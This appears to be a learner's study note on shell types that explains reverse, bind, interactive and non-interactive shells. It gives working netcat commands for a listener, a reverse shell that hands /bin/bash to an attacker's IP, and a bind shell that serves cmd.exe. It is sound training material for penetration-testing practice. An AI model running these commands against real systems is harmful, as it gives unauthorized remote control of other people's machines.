#linux

Shell is basically the a cli (command line enviroment), which means it communicates with the system directly, like when you press "Power off", basically runs the same command as we do, so communicates the shell virtually. 

- Reverse shells:
	The target machine connects to your pc, and by this it allows you to run commands in the back of it is system.

- Bind shells:
	We connect directly to the target which is already listening, but it is filtered by a firewall.

- Interactive shells:
	Interactive shell is when you use a complex CLI, like bash zsh or powershell, and these allows you to interact with programs after executing them.

- Non-interactive shells
	With non-interactive shells, we are limited to use commands, and those that does not requires user interaction, will not run properly. For example, we can not connect to an ssh account trough it.
# Reverse Shell with NC

For example, we can use  the `sudo nc -lvnp 4444` command to start a listener on the attacking machine, and start a connection request from the target machine with the command `nc <LOCAL-IP> 4444 -e /bin/bash`


The syntax for starting a netcat listener using Linux is this:

`nc -lvnp <port-number>`

- **-l** is used to tell netcat that this will be a listener
- **-v** is used to request a verbose output
- **-n** tells netcat not to resolve host names or use DNS. Explaining this is outwith the scope of the room.
- **-p** indicates that the port specification will follow.

# Bind Shell with NC

First, we start a listener on the target, and e.g. telling it to run cmd.exe with the following command `nc -lvnp 5555 -e "cmd.exe"` then, we can connect from the attacking machine via the command ``nc MACHINE_IP 5555``
